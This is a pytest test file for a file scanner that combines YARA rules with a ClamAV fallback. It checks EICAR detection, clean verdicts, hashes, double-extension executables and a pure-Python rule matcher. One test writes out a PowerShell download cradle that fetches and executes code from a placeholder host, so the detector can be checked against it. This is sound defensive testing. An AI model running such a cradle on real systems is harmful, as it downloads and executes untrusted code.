"""Scanner unit tests: YARA + ClamAV/fallback verdicts."""

from __future__ import annotations

import hashlib
from pathlib import Path

import pytest

from src.scanner import Scanner
from tests.conftest import CLEAN_FILE, EICAR_FILE, EICAR_STRING


def test_eicar_file_is_flagged_by_yara():
    scanner = Scanner()
    verdict = scanner.scan_file(EICAR_FILE)
    assert verdict.verdict == "flagged"
    assert verdict.flagged is True
    assert "EICAR_Test_File" in verdict.yara_matches


def test_eicar_file_is_flagged_by_clamav_fallback():
    # No ClamAV binary in this environment: the labelled fallback must
    # still catch the harmless EICAR test signature, and must say so.
    scanner = Scanner()
    verdict = scanner.scan_file(EICAR_FILE)
    assert verdict.clamav_result.startswith("infected:")
    assert "Eicar-Test-Signature" in verdict.clamav_result
    if scanner.clamav.engine == "signature-fallback":
        assert verdict.clamav_engine == "signature-fallback"


def test_clean_file_is_clean():
    scanner = Scanner()
    verdict = scanner.scan_file(CLEAN_FILE)
    assert verdict.verdict == "clean"
    assert verdict.flagged is False
    assert verdict.yara_matches == []
    assert verdict.clamav_result == "clean"
    assert verdict.reasons == []


def test_verdict_carries_sha256_and_size():
    scanner = Scanner()
    verdict = scanner.scan_file(CLEAN_FILE)
    assert verdict.sha256 == hashlib.sha256(CLEAN_FILE.read_bytes()).hexdigest()
    assert verdict.size_bytes == CLEAN_FILE.stat().st_size
    assert len(verdict.sha256) == 64


def test_suspicious_powershell_script_is_flagged(tmp_path):
    script = tmp_path / "evil.ps1"
    script.write_text(
        "Invoke-WebRequest -Uri http://example.invalid/x -OutFile x.exe\n"
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/y')\n"
    )
    verdict = Scanner().scan_file(script)
    assert verdict.verdict == "flagged"
    assert "Suspicious_PowerShell_Download_Cradle" in verdict.yara_matches


def test_double_extension_executable_is_flagged(tmp_path):
    blob = tmp_path / "invoice.pdf.exe"
    blob.write_bytes(b"MZ" + b"\x00" * 64 + b"This program cannot be run in DOS mode")
    verdict = Scanner().scan_file(blob)
    assert verdict.verdict == "flagged"
    assert "Suspicious_Embedded_PE" in verdict.yara_matches


def test_missing_file_raises():
    with pytest.raises(FileNotFoundError):
        Scanner().scan_file("/nonexistent/nope.bin")


def test_pure_python_fallback_matches_eicar(tmp_path):
    """The fallback matcher evaluates the same rule files without libyara."""
    from src.yara_fallback import PurePythonYaraMatcher

    matcher = PurePythonYaraMatcher(
        sorted((Path(__file__).resolve().parent.parent / "rules").glob("*.yar"))
    )
    assert "EICAR_Test_File" in matcher.match(EICAR_FILE)
    assert matcher.match(CLEAN_FILE) == []


def test_pure_python_fallback_at0_rule(tmp_path):
    """`$mz at 0` only fires when MZ is at offset 0, not later."""
    from src.yara_fallback import PurePythonYaraMatcher

    matcher = PurePythonYaraMatcher(
        [Path(__file__).resolve().parent.parent / "rules" / "suspicious_pe.yar"]
    )
    at_zero = tmp_path / "a.bin"
    at_zero.write_bytes(b"MZ" + b"\x00" * 10)
    later = tmp_path / "b.bin"
    later.write_bytes(b"hello world MZ" + b"\x00" * 10)
    assert "Suspicious_Embedded_PE" in matcher.match(at_zero)
    assert "Suspicious_Embedded_PE" not in matcher.match(later)


def test_eicar_string_constant_matches_test_file():
    assert EICAR_FILE.read_bytes() == EICAR_STRING
